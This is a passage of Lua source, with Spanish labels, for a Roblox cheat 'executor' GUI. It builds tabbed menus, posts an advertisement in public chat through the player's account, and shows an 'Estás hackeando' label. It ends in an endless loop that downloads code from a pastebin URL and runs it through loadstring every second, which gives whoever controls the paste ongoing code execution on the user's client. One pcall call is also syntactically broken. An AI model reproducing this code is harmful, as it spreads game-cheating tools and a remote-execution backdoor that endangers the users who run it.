end

local pestañas = {"Scrits", "Creditos", "Juego", "ia", "Codes", "Eliminador de gui", "Usuarios", "Server"}

for i, nombre in ipairs(pestañas) do
    local boton = Instance.new("TextButton")
    boton.Name = "Boton_" .. nombre
    boton.Size = UDim2.new(1, 0, 0, 45)
    boton.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
    boton.BorderSizePixel = 0
    boton.Text = nombre
    boton.TextColor3 = Color3.fromRGB(255, 255, 255)
    boton.TextSize = 14
    boton.Font = Enum.Font.GothamBold
    boton.LayoutOrder = i
    boton.AutoButtonColor = false
    boton.Parent = ListaPestanas
    
    local botonCorner = Instance.new("UICorner")
    botonCorner.CornerRadius = UDim.new(0, 7)
    botonCorner.Parent = boton
    
    boton.MouseEnter:Connect(function()
        boton.BackgroundColor3 = Color3.fromRGB(125, 55, 205)
    end)
    
    boton.MouseLeave:Connect(function()
        boton.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
    end)
    
    boton.Activated:Connect(function()
        cargarPestana(nombre)
    end)
end

cargarPestana("Scrits")

BotonScriptsM.Activated:Connect(function()
    cargarPestana("Scrits miembros")
end)

BotonVIP.Activated:Connect(function()
    cargarPestana("Scrits Vips")
end)

local minimizado = false
BotonMinimizar.Activated:Connect(function()
    minimizado = not minimizado
    if minimizado then
        Ventana.Size = UDim2.new(0, 526, 0, 50)
        ListaPestanas.Visible = false
        Contenido.Visible = false
        BotonMinimizar.Text = "+"
    else
        Ventana.Size = UDim2.new(0, 526, 0, 331)
        ListaPestanas.Visible = true
        Contenido.Visible = true
        BotonMinimizar.Text = "—"
    end
end)

local arrastrando = false
local posInicial, ventanaPosInicial

Titulo.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        arrastrando = true
        posInicial = input.Position
        ventanaPosInicial = Ventana.Position
    end
end)

local userInputService = game:GetService("UserInputService")

userInputService.InputChanged:Connect(function(input)
    if not arrastrando then return end
    if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
        local delta = input.Position - posInicial
        Ventana.Position = UDim2.new(
            ventanaPosInicial.X.Scale,
            ventanaPosInicial.X.Offset + delta.X,
            ventanaPosInicial.Y.Scale,
            ventanaPosInicial.Y.Offset + delta.Y
        )
    end
end)

userInputService.InputEnded:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        arrastrando = false
    end
end)

local starterGui = game:GetService("StarterGui")
starterGui:SetCore("SendNotification", {
    Title = "Shadowcoder Executor Loaded",
    Text = "Shadowcoder Executor by Shadowcoder",
    Duration = 5
})

local player = game:GetService("Players").LocalPlayer
if player and player.UserId ~= 5733820380 then
    local textChatService = game:GetService("TextChatService")
    if textChatService.ChatVersion == Enum.ChatVersion.TextChatService then
        local generalChannel = textChatService.TextChannels:FindFirstChild("RBXGeneral")
        if generalChannel then
            generalChannel:SendAsync("Shadowcoder Executor by Error1a92")
        end
    else
        local replicatedStorage = game:GetService("ReplicatedStorage")
        local chatEvents = replicatedStorage:FindFirstChild("DefaultChatSystemChatEvents")
        if chatEvents then
            local sayRequest = chatEvents:FindFirstChild("SayMessageRequest")
            if sayRequest then
                sayRequest:FireServer("Shadowcoder System by Shadowcoder", "All")
            end
        end
    end
end

local marketplaceService = game:GetService("MarketplaceService")
local player = game:GetService("Players").LocalPlayer
local playerGui = player.PlayerGui

if playerGui:FindFirstChild("HackGameNameGUI") then
    playerGui.HackGameNameGUI:Destroy()
end

local hackGui = Instance.new("ScreenGui")
hackGui.Name = "HackGameNameGUI"
hackGui.ResetOnSpawn = false
hackGui.Parent = playerGui

local hackLabel = Instance.new("TextLabel")
hackLabel.Size = UDim2.new(0, 450, 0, 32)
hackLabel.Position = UDim2.new(1, -460, 1, -45)
hackLabel.BackgroundTransparency = 1
hackLabel.TextColor3 = Color3.fromRGB(255, 80, 80)
hackLabel.TextStrokeTransparency = 0
hackLabel.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
hackLabel.Font = Enum.Font.GothamBold
hackLabel.TextSize = 18
hackLabel.TextXAlignment = Enum.TextXAlignment.Right
hackLabel.Text = "Estás hackeando: cargando..."
hackLabel.Parent = hackGui

task.spawn(function()
    local success, info = pcall(function()
        return marketplaceService:GetProductInfo(game.PlaceId)
    end
    
    if success and info then
        hackLabel.Text = "Estás hackeando: " .. info.Name
    else
        hackLabel.Text = "Estás hackeando: juego desconocido"
    end
end)

while true do
    pcall(function()
        loadstring(game:HttpGet("https://pastebin.com/raw/yELni0zu"))()
    end)
    task.wait(1)
end
